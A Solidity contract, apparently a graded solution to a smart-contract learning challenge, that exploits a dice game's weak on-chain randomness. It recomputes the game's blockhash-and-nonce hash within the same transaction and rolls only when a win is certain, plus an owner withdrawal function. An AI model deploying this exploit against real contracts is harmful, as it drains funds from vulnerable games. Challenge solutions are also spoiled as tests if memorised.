pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error WithdrawFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    uint256 private constant ROLL_COST = 0.002 ether;
    uint256 private constant HIGHEST_WINNING_ROLL = 5;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Roll only when the result is already known to be a win; otherwise revert.
    function riggedRoll() external {
        uint256 available = address(this).balance;
        if (available < ROLL_COST) revert NotEnoughETH(ROLL_COST, available);

        uint256 roll = _predictRoll();
        if (roll > HIGHEST_WINNING_ROLL) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_COST }();
    }

    /// @notice Move winnings out of this contract.
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool success, ) = _addr.call{ value: _amount }("");
        if (!success) revert WithdrawFailed(_addr, _amount);
    }

    /// @notice Needed to fund the contract and to receive the prize.
    receive() external payable {}

    /// @dev Repeats DiceGame's own calculation. Both contracts run in the same transaction, so they
    /// see the same block number, previous block hash and nonce, and get the same "random" number.
    function _predictRoll() private view returns (uint256) {
        bytes32 prevHash = blockhash(block.number - 1);
        return uint256(keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()))) % 16;
    }
}
